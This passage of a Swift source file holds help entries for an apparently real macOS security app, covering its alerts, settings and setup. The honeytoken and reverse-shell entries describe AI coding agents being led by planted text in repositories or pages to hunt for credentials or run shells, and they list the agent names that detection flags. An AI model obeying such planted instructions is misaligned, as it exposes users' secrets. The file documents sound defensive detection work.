                • Applies to: Web & Mail Protection, ClamAV quick / folder scans, and the patrol's scheduled scan alike.
                • Behavior: the file stays where it is. "EICAR test signature detected (harmless)" is recorded in "🔔 Notification History…".
                • Why: warning banners for non-threats would bury the alerts that really matter.
                """,
                recommendation: """
                1. No action needed. If you placed the file for testing, delete it once you've confirmed the result.
                2. You can confirm scanning works by checking the notification history for the record.
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ Pickle Format AI Model Download Detected",
                summary: "Shown when a `.pkl` / `.pickle` / `.pt` AI model file is downloaded. The Pickle format can run arbitrary code just by being loaded.",
                details: """
                • Cause: a model file was saved from Hugging Face, Civitai, or similar.
                • Automatic defense: warning only (the file isn't quarantined).
                """,
                recommendation: """
                1. Don't load models unless they come from a trusted official source.
                2. Where possible, use the same model in `.safetensors` or `.gguf` format.
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 CRITICAL AUTO-DEFENSE: Ransomware Activity Blocked",
                summary: "The urgent notification and emergency window shown when a decoy (canary) file was modified, deleted, or renamed and air-gap containment, refusal of incoming sharing connections, and a pause of the suspected process were triggered.",
                details: """
                • Cause: a process such as ransomware trying to encrypt or destroy files in your user folders (or a simulation run).
                • Automatic defense: all traffic cut plus Wi-Fi radio off, incoming SMB / Screen Sharing connections refused, and the suspected process paused (SIGSTOP). The emergency window shows whether the cutoff succeeded, the suspected process, and files that may have been affected. Remote Login (SSH) is left running during an isolation; pf's block on all traffic drops connections to it from other machines.
                • The notice "Ransomware-like writes detected; the network was isolated", or "Activity that may be ransomware was detected" until the cut is confirmed (shown by the rules that look at the pattern of writes, such as the entropy detection): in this version, these rules do not stop any process. Only the network is cut and you are notified, so the writing process may keep running. The pause above applies to the bait-file detection.
                """,
                recommendation: """
                1. Save your open work and quit every suspicious app.
                2. In Activity Monitor, look for processes with spiking CPU or disk writes and force-quit any you don't recognize.
                3. Check the possibly affected files and your backups (Time Machine and so on).
                4. Once safe, release containment from the emergency window (networking is restored, the paused process resumed, and the bait files regenerated).
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect Detected Malware — Network Cut Automatically",
                summary: "The emergency window and notification shown when Apple's XProtect / XProtect Remediator convicted a file as malware and the XProtect-linked auto-cutoff engaged air-gap containment.",
                details: """
                • Cause: Apple's malware engine judged a file you downloaded or ran to be malicious.
                • Automatic defense: all traffic cut, Wi-Fi radio off, and connections that were already open are cut. An XProtect finding is high confidence, so it is not restored after 10 minutes: after up to 1 hour of full cutoff it drops to a degraded mode (no new outbound connections) until you release it. The detecting process, category, and Apple's detection message are recorded.
                """,
                recommendation: """
                1. Identify the files or apps you just downloaded or ran and delete them.
                2. Run a ClamAV scan and the security audit, and check auto-launch registrations (LaunchAgents) for anything suspicious.
                3. Once safe, release containment from the emergency window.
                4. The status is also available via the MCP tool `get_runtime_threat_status`.
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper blocked an unsigned app from running",
                summary: "A log record that macOS Gatekeeper blocked an app without a signature or notarization from launching. It is not notified; it is kept only in the notification history (it appeared whenever a development tool ran and could not be judged from its content). No automatic cutoff.",
                details: """
                • Cause: you tried to open an unsigned app from the internet or your own development build.
                • Automatic defense: none (kept only in the notification history). The XProtect-linked cutoff engages only when XProtect actually detects malware.
                """,
                recommendation: """
                1. If you recognize it (e.g. your own build), no action is needed.
                2. If not, check the signing authority with "Inspect File/App Safety…" and delete it if suspicious.
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 Suspicious command execution detected / ⚠️ Suspicious Command Detected in Clipboard",
                summary: "Shown when a command matching the ClickFix technique was run in Terminal (detected from shell history) or copied to the clipboard.",
                details: """
                • Cause: you were led to a fake CAPTCHA or a fake error page saying "run this command to fix it". Reverse-shell one-liners and Base64-decoded content piped into a shell or osascript are flagged.
                • Automatic defense (run in Terminal, Pro, off by default): air-gap containment (Wi-Fi radio not turned off), restored automatically within 10 minutes. If the command's URL matches a known official installer (rustup, Docker, Homebrew, uv/astral, deno, bun, or nvm), it sends a notify-only alert instead of cutting the network.
                • Automatic defense (copied, on by default): the clipboard is cleared immediately.
                """,
                recommendation: """
                1. If you only copied it, close that web page and don't paste or run anything.
                2. If you ran it, check that your Keychain, browser-saved passwords, and crypto wallets are safe, and change important passwords from another trusted device.
                3. Check auto-launch registrations (LaunchAgents / Daemons) for anything suspicious and run a ClamAV scan.
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 New auto-launch registration detected",
                summary: "Shown when a new LaunchAgent / LaunchDaemon was registered and judged suspicious (it launches a script interpreter directly, has an invalid signature, and so on).",
                details: """
                • Cause: malware such as an infostealer registering itself to survive reboots, or an app installer adding one.
                • Automatic defense: notification only (the registration itself can't be prevented). The notification shows the plist path and the reason.
                """,
                recommendation: """
                1. Check whether you just installed an app yourself. If so, no action is needed.
                2. If not, delete the plist shown in the notification and the script or app it launches.
                3. Restart the Mac afterwards and run a ClamAV scan.
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 Suspicious entry detected in a place that runs automatically",
                summary: "Shown when a suspicious line appears in a shell start-up file (such as `.zshrc`), `~/.ssh/rc`, a periodic script, a git hook, or a Folder Action script, or when a suspicious login/logout hook is set.",
                details: """
                • Cause: malware such as an infostealer writing itself in so that it runs at every login or boot, or you or a tool you use editing the file.
                • Automatic defense: notification only (the write itself can't be prevented). The notification shows the file path, the suspicious line and the reason.
                """,
                recommendation: """
                1. Check whether you just edited that file or installed a tool yourself. If so, no action is needed.
                2. If not, delete the line shown in the notification. For a login/logout hook, remove the hook setting itself.
                3. Also delete the program that line calls, restart the Mac and run a ClamAV scan.
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 Suspected Reverse Shell Detected",
                summary: "The input and output of a shell or interpreter are tied to a connection to an external server. An attacker may be controlling this Mac remotely.",
                details: """
                • What the notification shows: the program's path and PID, the peer address, the parent process and the command line.
                • Common causes: the install script of a malicious package, a ClickFix command pasted after a fake error page, or a command run by an AI agent that was led astray. A legitimate remote-control tool that hands a shell to an external server can also trigger it.
                • Automatic response: notification only. Neither the process nor the network is stopped.
                """,
                recommendation: """
                1. Read the path, parent process and command in the notification and check whether it was your own action.
                2. If you do not recognise it, turn Wi-Fi off or unplug the cable, then end the process.
                3. Find where it was started from (the parent process, the command run just before, the process-exec recorder's log = feat_exec_recorder) and change any credentials that may have leaked.
                4. If it is a use you recognise, allow it with the menu item "Add the latest reverse-shell detection to the allow list…".
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 Network Settings Differ From Before",
                summary: "The DNS servers, router or proxy auto-config (PAC) that the connected network handed out differ from what the same network gave before. A rogue DHCP server or a WPAD man-in-the-middle attack is possible.",
                details: """
                • What the notification shows: the network name, and the DNS server, router or PAC host you had not seen before, or that WPAD was turned on.
                • A DNS server added to the saved settings of a service (shown with the service name): it was written by `networksetup -setdnsservers` or the Network pane, by you, an administrator or a program, and which one cannot be told. If you did not do it, change the DNS servers back in System Settings > Network.
                • Harmless causes: a replaced router, a provider change or a settings change; an administrator changing settings on a company or school network.
                • Automatic response: notification only. No setting is changed and no traffic is blocked. The same notice is sent only once.
                """,
                recommendation: """
                1. If you know you changed the router or provider, accept it with the menu item "Update the network settings baseline to the current state…".
                2. If you do not, stop using that network and switch to a trusted connection such as a mobile link.
                3. If WPAD was turned on, turn off "Auto Proxy Discovery" in System Settings > Network > your connection > Details > Proxies.
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ Risky Docker Container Configuration Detected",
                summary: "Notifies you that a container started with `--privileged` or with `docker.sock` mounted has just started.",
                details: """
                • Cause: privileged containers and Docker socket mounts let a container control the host, creating a container-escape risk.
                • Automatic defense: none (notification only).
                """,
                recommendation: """
                1. If it's intentional (e.g. a monitoring agent), no action is needed.
                2. Otherwise, check the container with `docker ps` and `docker inspect` and stop it.
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 Critical system file tampering detected",
                summary: "Shown when a change, deletion, or new file is detected among critical files such as sudoers, SSH configuration, PAM, hosts, or root's authorized_keys.",
                details: """
                • Cause: a configuration change by an administrator (`sudo visudo`, editing SSH settings), a change by software, or an attacker escalating privileges or planting a backdoor.
                • Automatic defense: notification only. The new state is never accepted as legitimate automatically.
                • Related: "Critical file tamper detection isn't working" means scans have repeatedly failed because the privileged helper couldn't be reached.
                • SSH clue: the notification adds the SSH sessions logged in during the same period (from 30 minutes before the change): source, account, authentication method and whether the session is still open. It is only a clue from overlapping times and cannot tell whether that session changed the file (this Mac does not record which process wrote to it). If no SSH login was found, it says so.
                """,
                recommendation: """
                1. Check whether you or an administrator changed the files shown in the notification.
                2. If not, look for `NOPASSWD` entries in `/etc/sudoers`, unknown keys in `authorized_keys`, and similar, and remove them.
                3. Change the administrator password and run the security audit.
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 Log Audit: log lines of a known kind detected",
                summary: "Sent by the scheduled log audit when it finds log lines whose kind and next step are clear, such as authentication failures and permission changes. The title shows the kind and the count.",
                details: """
                • Cause: written per kind on the notice's Cause line (for example a wrong sudo password, a refused SSH login, or a Gatekeeper block).
                • Contents: the conclusion, what to do, the cause, the program and its signature, when it first appeared, how often this kind occurred before, and the check command. The severity is fixed per kind.
                • Automatic defense: none (notification only).
                """,
                recommendation: """
                1. If it was your own action (your own sudo, your own failed login), no action is needed.
                2. If you do not recognize it, follow the notice's action and look at the log lines with its check command.
                3. If unsure, use "Copy Materials for AI Consultation" to ask an AI assistant.
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 Confidential Key Detected in Clipboard",
                summary: "Tells you an API key or private key (OpenAI, Anthropic, GitHub, AWS, and so on) is on the clipboard.",
                details: """
                • Cause: you copied an API key, token, or private key.
                • Automatic defense: notification only (the clipboard isn't cleared).
                """,
                recommendation: """
                1. Be careful not to paste it into a website or AI chat by mistake.
                2. When done, copy some other text to overwrite it.
                3. If you shared it by mistake, revoke and reissue the key in the service's console immediately.
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 Credential Honeytoken Access Detected",
                summary: "Tells you a decoy credential file RoamSwitch planted (for example ~/.aws/credentials) was read.",
                details: """
                • What the notification shows: the decoy file's path, the accessing program (path and PID), its parent process, and the command (secrets masked).
                • When the accessor cannot be identified: the notification says so and shows what was checked (the processes holding the file open, the process-exec record). The reading process has often exited already; if the process-exec recorder is on, the commands that started at the same moment are listed (they did not necessarily read the file). If "Record of processes that open files" is on (Process Execution Log window), the reading process itself is named with its PID, parent, command and signature and the guesses are left out; if it is off, paused for load or had not started yet, the notification says which.
                • Automatic defense: notification and record only (a related decoy is added; the network is not cut).
                • When an AI agent read it: if the reading process or one of its ancestors (up to eight levels up) is an AI coding agent (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush), the alert names the agent and its PID. The usual cause is text in a repository, page or issue the agent read that told it to look for credentials. The alert asks you to check the instructions you gave the agent and what it was given to read.
                """,
                recommendation: """
                1. Look at the accessing path and command and check whether you ran it yourself.
                2. If you don't recognize it, check the program's location and signature, stop it, and revoke and reissue the credentials involved (AWS keys, SSH keys, Docker auth, and so on).
                3. If the accessor is unknown, turn on the process-exec recorder; from then on the notification lists the commands that started at the same moment (feat_exec_recorder). To have the reading process named itself, turn on "Record of processes that open files" in the same window.
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 Automatic Network Cutoff Failed",
                summary: "An urgent warning shown when an emergency cutoff (ransomware, ARP spoofing, XProtect detection, ClickFix, and so on) was attempted but the pf full block couldn't be applied.",
                details: """
                • Cause: the privileged helper didn't respond (not approved, stopped, or timed out). Shown after 3 failed retries.
                • If the helper does not answer at all, the title is “Could Not Confirm the Automatic Network Cutoff”.
                • Current state: inbound traffic may be blocked by the Application Firewall, but outbound traffic has not been stopped.
                """,
                recommendation: """
                1. Turn Wi-Fi off or unplug the network cable immediately.
                2. Deal with the threat (quit processes, run scans).
                3. Then check the helper's status (faq_helper_troubleshooting).
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsEn() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "Registered Networks & Per-Network Protection Levels",
                summary: "Register the current network as Home, Work, Tethering, and so on, and set each network's protection level (Trusted / Standard protection / Maximum Lockdown).",
                details: """
                • Register: Register Current Network → Register as ‘Home’ (Trusted) / Register as ‘Work’ (Network protection level: Standard protection) / Register as ‘Tethering’ (Network protection level: Standard protection) / Register with Custom Name…. Networks are identified by the gateway's MAC address.
                • Change level: pick the network under "Current Network: …" or "Trusted Networks (n)" and choose 🟢 / 🟡 / 🔴.
                • Rename or remove: Rename…, Unregister, or Delete Registration.
                """,
                recommendation: "Home as 🟢 Trusted and work or tethering as 🟡 Standard protection work well. Shared office Wi-Fi is safer left unregistered, under Maximum Lockdown."
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "Default Away Protection (Level for Unregistered Networks)",
                summary: "Chooses the protection level applied automatically when you join a network you haven't registered. Initially 🔴 Maximum Lockdown.",
                details: """
                • Setting: "Default Away Protection: …" in the menu, then 🟢 Trusted / 🟡 Standard protection / 🔴 Maximum Lockdown.
                • Also affects features conditioned on being on an untrusted network, such as DNS Threat Protection (away-only), VPN auto-connect, gateway ARP/NDP pinning, and Bluetooth auto-off.
                """,
                recommendation: "If you don't use sharing services or AirDrop while away, leaving it at Maximum Lockdown is strongly recommended."
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "Manual Override & Forgetting-to-Revert Protection",
                summary: "Temporarily set a protection level by hand for a chosen duration. It reverts to automatic detection when the time is up or the network changes, so you don't forget to restore protection.",
                details: """
                • Setting: Manual Override → a level (🟢 / 🟡 / 🔴) → a duration.
                • Durations: Until Disconnected (Recommended), For 1 Hour, For 4 Hours, Until Manually Cleared.
                • Clear: Manual Override → Revert to Auto-Detection, or "🔄 Clear Manual Override (Auto)" at the top of the menu.
                • Releasing air-gap containment also clears any manual override.
                """,
                recommendation: "When loosening protection temporarily for a presentation or development work, use Until Disconnected or For 1 Hour so you're never left unprotected away from home."
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "Guards Turned On Automatically with Pro, and Opt-In Guards",
                summary: "The first time a Pro license is activated, the autonomous defense guards that mostly notify, rarely misfire and need no extra permission or setup are turned on automatically. Anything that could get in the way of normal use, or that needs extra permissions, setup or outside communication, stays opt-in. After that, the on/off choice you make for each guard is respected.",
                details: """
                • Turned on automatically (once, at first Pro activation): auto-block of unknown listening ports, incoming port scan detection (including the 10-minute auto-block of the scanning source), SSH brute-force detection (works only while Remote Login is on), ransomware bait-file detection and entropy-based detection, credential honeytokens, auto-block on ARP spoofing, automatic network cutoff on XProtect malware detection, scheduled log audit, critical system file tamper monitoring, dependency lockfile tamper monitoring, live reverse-shell detection, and network settings change monitoring. When the ARP and XProtect cutoffs are turned on, a one-time notice explains this.
                • On by default with Pro: Web & Mail Protection, auto-launch registration (LaunchAgent/Daemon) monitoring, DNS Threat Protection (applied on away networks only), and Link Guard (auto-block of clearly fraudulent sites).
                • Off by default (opt-in): ClickFix auto-block, Docker risk detection, BadUSB physical port guard, USB storage auto-block, gateway ARP/NDP pinning, Bluetooth auto-off, process execution log, browser credential access monitoring, VPN tunnel, Sensor pairing, active vulnerability verification, and npm signature verification. Each of them can interrupt normal use (network cutoff, input devices, external drives, audio), needs an extra permission or install (Full Disk Access, Accessibility, blueutil), needs settings of your own such as an allow-list, or contacts an outside server. The DNS Threat Protection provider is your choice.
                • On by default even in the free edition: clipboard protection (API keys and ClickFix commands).
                • Guards added in later versions get their own one-time default for existing Pro users. A guard you turn off stays off, even if the license is activated again. If the license is removed, Pro-only guards are turned off, and the ones that were on come back on by default at the next Pro activation.
                • Menu marks: ✅ means the setting is on and the guard works. 🟡 means it works only in part (helper not connected, system extension waiting for approval, some files unreadable). ⚠️ means the setting is on but the guard is not working (Pro is not active, helper not connected, input unreadable, nothing to watch, no decoy could be placed). The reason is shown in brackets at the end of the item and in its tooltip. The same state is liveState and liveStateReason in `get_guard_status`.
                • When the licence cannot be verified at launch: if the saved licence does not validate (Pro expired, issued for another Mac, bad signature), one notification names the protections that are still switched on but stopped, shortly after launch. Right after Pro is activated for the first time, one notification also lists what turned on, what you switch on yourself, and what still does not work (helper approval, system extension approval, Full Disk Access, registering watched folders).
                • Self-monitoring (restart after a crash): off by default. If you agree in the menu item "Self-monitoring…", the small watcher program inside the app is registered as a login item (you may need to approve it in System Settings). Its state is shown in the menu and in `get_detection_coverage` (liveState and liveStateReason of T1685). You turn it off from the same item, and uninstalling removes it. Once you turn it on, the watcher starts right away. If macOS asks for approval in System Settings, it runs after you approve it.
                • When macOS notifications are not allowed, or the style is "None", warnings do not appear on screen (they stay in the notification history). A line "Notifications are not allowed…" appears at the top of the menu and a banner in the diagnosis and notification history windows. The first-run guide also has a page on notifications and the permissions needed later (Full Disk Access, system extension, Accessibility, Location Services).
                """,
                recommendation: "After activating Pro, check the ✅ marks in the menu. Leave guards that don't fit your use (e.g. Docker if you don't use it) off, and turn on what you need (e.g. the VPN if you use public Wi-Fi often)."
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "USB / BadUSB Guard Settings (Keyboard Allowlist & Storage Permissions) (Pro)",
                summary: "Manage trusted keyboards and work USB storage devices in allowlists, and set storage permission to Read-only or Read & Write.",
                details: """
                • Open: Ports & Devices Monitor → "USB / BadUSB Guard Settings…".
                • Keyboards: added when you choose "Trust & Allow" in the approval window; remove them here.
                • Storage: added when you choose "Allow read-write" or "Allow as Read-Only" in the connection dialog; change permission or remove here. If you change a device that isn't connected, unplug and reconnect it for the change to apply.
                • The ClamAV scan on connection also runs for allowed devices. It runs in the background, and the device stays usable meanwhile.
                """,
                recommendation: "On Macs that handle sensitive data, registering storage as Read-only greatly reduces the risk of data leaks."
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "Web & Mail Protection Watched Folders (Pro)",
                summary: "Add, remove, or reset the folders monitored by download protection (FSEvents watching and automatic scans).",
                details: """
                • Default folders: `~/Downloads`, `~/Desktop`, `~/Documents`, and Mail's download folder.
                • Edit: "Web & Mail Protection (Auto-Scan Downloads) (Pro)" → "📁 Watched Folders" → "⚙️ Manage Watched Folders…".
                • Reset: "🔄 Reset to Default".
                • The recent scan history (up to 5 shown) and "Clear Scan History" are in the same menu.
                """,
                recommendation: "If you changed where your browser or chat apps save files, be sure to add that folder."
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "DNS Threat Protection Provider & Policy (Pro)",
                summary: "Choose the secure DNS provider that blocks malicious domains and when it applies (away only / always).",
                details: """
                • Setting: "DNS Threat Protection (Block Malware & C2) (Pro)" → "Provider: …" and "⚙️ Application Policy".
                • Providers: Quad9 (Auto-Block Malware & C2) / Cloudflare Security (1.1.1.2) / AdGuard DNS (Block Threats & Ads) / CleanBrowsing (Security Filter).
                • Policy: "Untrusted Wi-Fi Only (Recommended)" or "Always Active on All Networks (Including Trusted)". With away-only, the original DNS settings are restored on trusted networks.
                • The status item in the menu opens Network settings so you can confirm what's applied.
                """,
                recommendation: "For most people, Quad9 with the away-only policy is a good choice. Avoid the always-on policy where you need internal company DNS."
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "Link Guard Mode, Auto-Update, System Extension & Temporary Allow (Pro)",
                summary: "Configure Link Guard's mode, threat feed auto-update, system extension approval state, and how to allow sites blocked by mistake.",
                details: """
                • Mode: "Link Guard (phishing-connection detection) (Pro)" → "Off", "Ask first (block if no answer)", or "Auto-block clearly phishing sites (recommended)". Warn mode only works when the system extension is active.
                • Auto-update: click "Auto-update: on (receive-only)" to turn it off. It still works with the bundled data and homograph detection. The feed version and domain count are shown in the menu.
                • Enforcement point: "Enforcement: system extension (DoH-aware)", "Enforcement: hosts fallback", "Enabling system extension…", or a system extension error. While approval is pending, "Approve system extension (open System Settings)…" appears.
                • Allow / block: "Allow once (5 min)" on a block notification and "Allow" in the warning panel each allow the site for 5 minutes, and the allowance still ends on time if the app is quit and reopened. "Block" in the warning panel is remembered.
                """,
                recommendation: "Approve the system extension and use auto-block with auto-update on for the most effective protection."
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "VPN Tunnel Backend Settings (WireGuard / Tailscale) (Pro)",
                summary: "Choose the VPN tunnel backend, import a WireGuard config, pick a Tailscale exit node, and configure the kill switch.",
                details: """
                • Open: Ports & Devices Monitor → "VPN Tunnel (anti-MITM on untrusted networks) (Pro)" → Backend.
                • WireGuard: "Import WireGuard config (.conf)…" → "Auto-connect on untrusted networks". Also "Connect now", "Disconnect", and "Remove config". Status shows e.g. "🟢 Connected (last handshake Ns ago)", and the kill switch is always on. If `wireguard-tools` is missing, setup guidance appears.
                • Tailscale: pick an exit node under Exit Node ("(none — protection off)" disables it). Also "Refresh candidates" and "Refresh status". "Kill-switch: on (HTTPS and DNS are not stopped)" is optional and off by default. HTTPS (port 443), DNS, DHCP, ping and the UDP that Tailscale uses are not stopped.
                • Example status lines: "⚪️ Not connected (choose 'Connect now' to connect)", "🟡 Selected exit node is offline".
                """,
                recommendation: "If you already use Tailscale, choose Tailscale; otherwise your VPN provider's WireGuard config is the easiest option."
            ),
            LocalizedEntry(
                id: "set_language",
                title: "Display Language (App and MCP Answers)",
                summary: "RoamSwitch can be displayed in 10 languages (日本語, English, 简体中文, 繁體中文, 한국어, Deutsch, Français, Español, Italiano, Português). MCP server answers and this knowledge base use the same language.",
                details: """
                • Setting: choose under "Language / 言語" in the menu. "Follow System Settings" uses macOS's preferred language.
                • MCP: the MCP server reads the language chosen in the app. When following the system and the system language isn't supported, answers are in English.
                • The `get_app_help` tool takes a `language` argument to pick the answer language per call. Searches match keywords in any language.
                """,
                recommendation: "To talk to your AI assistant in a different language from the app, use the `language` argument of `get_app_help`."
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingEnSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "Free vs. Pro Lifetime",
                summary: "The free edition includes automatic network-based protection switching, the security audit, and a range of manual inspection tools, with no time limit. Pro unlocks automatic containment, real-time defenses, and patrol warnings.",
                details: """
                [Free]
                • Automatic 3-level PF packet filter switching per network, with incoming sharing connections refused and AirDrop stopped, both restored automatically
                • Mac Security Audit, XProtect status, and file/app safety inspection
                • Lists of exposed ports and USB devices
                • Link Safety Audit, manual secret / API key leak audit, clipboard protection
                • Package CVE scan, active vulnerability verification, Mac Security Log Audit, notification history
                • Manual ClamAV scans and quarantine management
                • MCP server integration
                [Pro Lifetime (one-time ¥2,980 / $19.99, up to 2 Macs)]
                • Ransomware bait-file detection with air-gap, XProtect-linked auto-cutoff, ClickFix defense
                • Unknown listening port auto-block, dev server isolation
                • ARP spoofing auto-block, gateway ARP/NDP pinning, VPN tunnel (WireGuard / Tailscale), Evil Twin warnings
                • BadUSB keyboard guard, USB storage auto-block
                • Web & Mail Protection (auto-scan, quarantine, Pickle warnings), DNS Threat Protection, Link Guard
                • Auto-launch registration monitoring, Docker risk detection, critical file tampering monitor, scheduled log audit
                • Bluetooth auto-off, real-time threat notifications, patrol warnings, definition updates and scheduled scans, CSV export of logs
                """,
                recommendation: "Choose Pro if you need automatic containment, real-time defense, and background monitoring."
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "Setting Up ClamAV (Virus Scanning) and Homebrew",
                summary: "Virus scanning uses the open-source ClamAV, installable with Homebrew. Without it, XProtect integration and all of RoamSwitch's own features still work.",
                details: """
                • Homebrew: the package manager for macOS (https://brew.sh/).
                • Steps:
                  1. Run Homebrew's official install command in Terminal (shown at https://brew.sh/).
                  2. Run `brew install clamav`. "📥 Install ClamAV via Homebrew…" in the menu also opens guidance.
                  3. Choose "🛡️ ClamAV (Free Antivirus)" → "🔄 Update Virus Database Now".
                • Enabled by ClamAV: quick scan (Downloads / Desktop), folder scan, scanning in Web & Mail Protection and USB storage, and the patrol's scheduled scan.
                • Without ClamAV: packet filtering, port monitoring, link analysis, the static signature check, and more still work.
                """,
                recommendation: "Install Homebrew and ClamAV if you want downloads and USB storage scanned automatically."
            ),
            LocalizedEntry(
                id: "faq_blueutil_setup",
                title: "Bluetooth Auto-Off (Pro) and blueutil Setup",
                summary: "Turning Bluetooth off automatically while away requires the open-source tool `blueutil`.",
                details: """
                • Background: macOS has no public API for apps to toggle Bluetooth power, so the CLI tool `blueutil` is used.
                • Steps:
                  1. Run `brew install blueutil` in Terminal (or use "📥 Install blueutil via Homebrew…" in the menu).
                  2. Enable Ports & Devices Monitor → "Auto-Off Bluetooth on Untrusted Networks (Pro)".
                • If not installed: nothing else is affected, and the menu shows "🔵 Bluetooth Auto-Off (Not Installed)".
                """,
                recommendation: "To avoid radio tracking and Bluetooth vulnerabilities on public Wi-Fi, run `brew install blueutil` and enable it."
            ),
            LocalizedEntry(
                id: "faq_helper_troubleshooting",
                title: "What to Do When “⚠️ Helper Not Connected” Appears",
                summary: "Recovery steps when RoamSwitch can't communicate with the privileged helper tool (RoamSwitchHelper).",
                details: """
                1. Choose "⚠️ Approve the helper…" in the menu and follow the steps shown.
                2. Open System Settings → General → Login Items & Extensions and make sure RoamSwitchHelper is on under Allow in the Background.
                3. Make sure RoamSwitch is in the Applications folder (faq_install_location).
                4. Press "Retry helper registration" in the onboarding window.
                5. If it still fails, run `sudo killall RoamSwitchHelper` in Terminal to restart the helper (launchd relaunches it automatically), then relaunch RoamSwitch.
                """,
                recommendation: "If the helper stops responding right after a macOS update, first check the Login Items toggle, then try `sudo killall RoamSwitchHelper`."
            ),
            LocalizedEntry(
                id: "faq_install_location",
                title: "App Location (Launched from Outside the Applications Folder)",
                summary: "macOS won't register the privileged helper for an app outside the Applications folder, so RoamSwitch must be placed in `/Applications` or `~/Applications` and launched from there.",
                details: """
                • Locations that can't register: Downloads or Desktop, running from a still-mounted disk image (.dmg), or Gatekeeper App Translocation having moved the app to a temporary read-only location.
                • Guidance: onboarding checks the location at launch and offers "Move to Applications & relaunch" or "Open Applications in Finder".
                • After moving: press "Check again" or relaunch, then approve the helper.
                """,
                recommendation: "Drag RoamSwitch from the disk image into the Applications folder and launch it from there."
            ),
            LocalizedEntry(
                id: "faq_system_extension_approval",
                title: "Approving Link Guard's System Extension",
                summary: "For Link Guard to work best (DoH-aware, warn mode), the content-filter system extension must be approved. Until then it uses the /etc/hosts fallback.",
                details: """
                • Steps: "Link Guard (phishing-connection detection) (Pro)" → "Approve system extension (open System Settings)…" → System Settings → General → Login Items & Extensions, then allow RoamSwitch's network extension.
                • After approval: the menu shows "Enforcement: system extension (DoH-aware)".
                • If a system extension error is shown: make sure the app is in the Applications folder, then re-select a Link Guard mode to retry.
                • This method needs no App Store review or entitlement application (Developer ID signed and notarized).
                • If you forgot to approve it: after 10 minutes of waiting you get a notification and the Link Guard item in the menu gets 🟡. You can open the screen at any time from "Approve the system extension (open System Settings)…" in the menu. Until it is approved only the /etc/hosts list is used.
                """,
                recommendation: "Approve the system extension so protection holds even when your browser uses DNS over HTTPS."
            ),
            LocalizedEntry(
                id: "faq_mcp_setup",
                title: "Setting Up the MCP Server (Claude Desktop, Claude Code, and Others)",
                summary: "How to register RoamSwitch's bundled MCP server with an MCP-capable AI client.",
                details: """
                • Binary path: `/Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Claude Desktop: add the binary path as `command` under `mcpServers` in `~/Library/Application Support/Claude/claude_desktop_config.json`.
                • Claude Code: `claude mcp add roamswitch /Applications/RoamSwitch.app/Contents/MacOS/RoamSwitchMCPServer`
                • Other clients (Codex CLI and more): https://roamswitch.com/mcp-setup.html
                • Answer language: follows the app's "Language / 言語" setting. `get_app_help` accepts a `language` argument per call.
                • Communication with the MCP server is local stdio only. The MCP tools that contact an external host are the opt-in, Pro-only `run_npm_audit_signatures` (npm registry) and `audit_url_safety` once its network checks are turned on (HEAD requests along a link's redirects, and DNS lookups for an email address; off by default). `run_active_vuln_scan` probes 127.0.0.1, and `get_exposed_ports` sends one HTTP GET to 127.0.0.1 per exposed port to read its headers. The diagnostic tools may send one ICMP ping to the default gateway on the LAN to look up its MAC address.
                """,
                recommendation: "Once registered, ask your AI something like “Check my Mac's security state with RoamSwitch” and it will explain the audit results."
            ),
        ]
    }

    // MARK: - Troubleshooting: operation

    private static func troubleshootingEnOperation() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_network_cut_off",
                title: "The Internet Suddenly Stopped Working (Air-Gap Containment / Protection Level)",
                summary: "RoamSwitch's emergency air-gap or Maximum Lockdown may be stopping traffic. How to find the cause and release it.",
                details: """
                • Check: look for an emergency window, and check notification history for alerts such as CRITICAL AUTO-DEFENSE, XProtect, ARP spoofing, or suspicious command execution. The Wi-Fi radio may also have been turned off.
                • Release: use the release button in the emergency window or the notification. Networking and the Wi-Fi radio come back.
                • Auto-restore: for low-confidence triggers (such as ClickFix), the helper's failsafe restores networking within 10 minutes even without releasing. For high-confidence triggers (a ransomware bait file, an XProtect finding) networking does not reopen by itself: after up to 1 hour it drops to degraded mode until you release it from the emergency window or notification. The same applies after quitting, a crash, or rebooting.
                • Right after boot: traffic may be restricted by the boot gate for up to 90 seconds.
                • Other causes: Maximum Lockdown blocks inbound but doesn't prevent normal outbound use such as web browsing. Also check the VPN kill switch (while the tunnel is down), DNS Threat Protection's resolver, and Link Guard blocks.
                """,
